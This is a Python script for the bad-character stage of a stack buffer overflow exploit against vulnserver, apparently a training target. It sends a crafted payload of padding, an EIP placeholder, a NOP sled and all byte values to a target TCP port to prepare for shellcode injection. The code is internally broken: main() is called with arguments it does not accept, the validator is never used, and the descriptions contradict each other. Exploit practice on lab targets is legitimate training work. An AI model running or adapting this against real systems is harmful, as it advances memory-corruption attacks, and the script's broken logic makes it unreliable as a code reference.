import socket
import argparse
import sys

def print_help():
    print("""
Badcharacter Checker for Buffer Overflow Vulnerability Detection & Preparation for Shellcode Injection
------------------------------------------------------------------------------------------------------

SYNOPSIS
    python3 badchars.py [-i IP] [-p PORT] [-off OFFSET] [-eval EIP_VALUE] [-h] [--help]
    python3 badchars.py [--ip IP] [--port PORT] [--offset OFFSET] [--eip-value EIP_VALUE] [-h] [--help]

DESCRIPTION
    Designed to check Overwrite Capability to EIP in buffer overflow vulnerabilities by sending a fixed pattern at offset.
    Use after verify jump from EIP to ESP using jump.py - Ideal for testing vulnserver by Sorathiya Viral.    
    
    Tested with vulnserver only, but can be adapted for other TCP services by modifying the payload and response handling logic.

OPTIONS
    -i IP       --ip IP             Target IP address (REQUIRED)
    -p PORT     --port PORT         Target TCP port (REQUIRED) [1-65535]
    -off OFFSET --offset OFFSET     Exact offset to EIP (REQUIRED)
    -eval VAL   --eip-value VAL     EIP value (8 hex chars, e.g., 41343341) (optional, default: 42424242)

    -h          --help              Show this help message and exit

VALID ARGUMENTS
    IP          : valid IPv4 format (xxx.xxx.xxx.xxx)
    PORT        : 1-65535
    OFFSET      : 16-10000 (exact offset to EIP identified with findoff.py)
    EIP_VALUE   : 8-character hex value (e.g., 41343341)

AUTHOR
    Sorathiya Viral - https://github.com/Sorathiya-Viral

VERSION
    1.0 (2026-02-07) - Added command-line options for IP, PORT, and OFFSET to make the script more flexible and reusable.
    """)
    sys.exit(0)


def validate_args(ip, port, offset, eip_value):
    """
    Standalone argument validator - returns True/False only.
    Note: This is a basic validation and can be enhanced with more robust checks
    """
    # IP validation (basic IPv4 format check)
    ip_parts = ip.strip().split('.')
    if len(ip_parts) != 4:
        return False
    for part in ip_parts:
        if not part.isdigit():
            return False
        num = int(part)
        if num < 0 or num > 255:
            return False
    
    # Port validation
    if not isinstance(port, int) or not (1 <= port <= 65535):
        return False
    
    # Length validations
    if not isinstance(offset, int) or offset < 16 or offset > 10000:
        return False
    
    # EIP value validation (if provided)
    if eip_value is not None:
        if not isinstance(eip_value, str) or len(eip_value) != 8:
            return False
        try:
            int(eip_value, 16)  # Check if it's a valid hex string
        except ValueError:
            return False
    
    return True

TARGET_IP   = "10.10.4.64"  # CHANGE
TARGET_PORT = 9999

OFFSET_EIP  = 152          # CHANGE: from overwrite.py
JMP_ESP     = b"BBBB"      # TEMP: just a placeholder while testing bad chars

# Common bytes to test; you can remove known bad ones as you discover them
BADCHAR_TEST = b"".join(bytes([x]) for x in range(1, 256))  # skip \x00 initially if you want

def main():
    padding = b"A" * OFFSET_EIP
    eip     = JMP_ESP
    nop     = b"\x90" * 16

    payload = padding + eip + nop + BADCHAR_TEST

    print(f"[*] Sending payload of length {len(payload)} for badchar analysis...")
    s = socket.socket()
    s.connect((TARGET_IP, TARGET_PORT))
    s.sendall(payload)
    s.close()

    print("[*] After the crash:")
    print("  - Use vulnserver's EBP/ESP memory walk and/or Immunity to view bytes after EIP.")
    print("  - Compare the sequence with BADCHAR_TEST.")
    print("  - Any byte that disappears, becomes 0x00, or is altered is a BAD CHAR.")
    print("  - Remove bad chars from your shellcode set and update BADCHAR_TEST if needed.")


if __name__ == "__main__":

    for arg in sys.argv[1:]:
        if arg in ['-h', '--help']:
            print_help()

    # Check for no args or help flag first
    if len(sys.argv) == 1:
        print("\n[!] No arguments provided. Use -h or --help for usage information.\n")

    parser = argparse.ArgumentParser(
        add_help=False,
        description='EIP overwrite checker for vulnserver to confirm that we can overwrite EIP at the identified offset.'
    )

    parser.add_argument('-i', '--ip', type=str, required=True, help='Target IP')
    parser.add_argument('-p', '--port', type=int, required=True, help='Target Port')
    parser.add_argument('-off', '--offset', type=int, required=True, help='Exact offset to EIP')
    parser.add_argument('-eval', '--eip-value', type=str, default='42424242', help='EIP value to overwrite (8 hex chars, default: 42424242)')

    try:
        args = parser.parse_args()
        main(args.ip, args.port, args.offset, args.eip_value)
    except SystemExit:
        print("\n[!] Something is wrong with the arguments provided .... Use following Help Manual for correct usage.\n")
        print_help()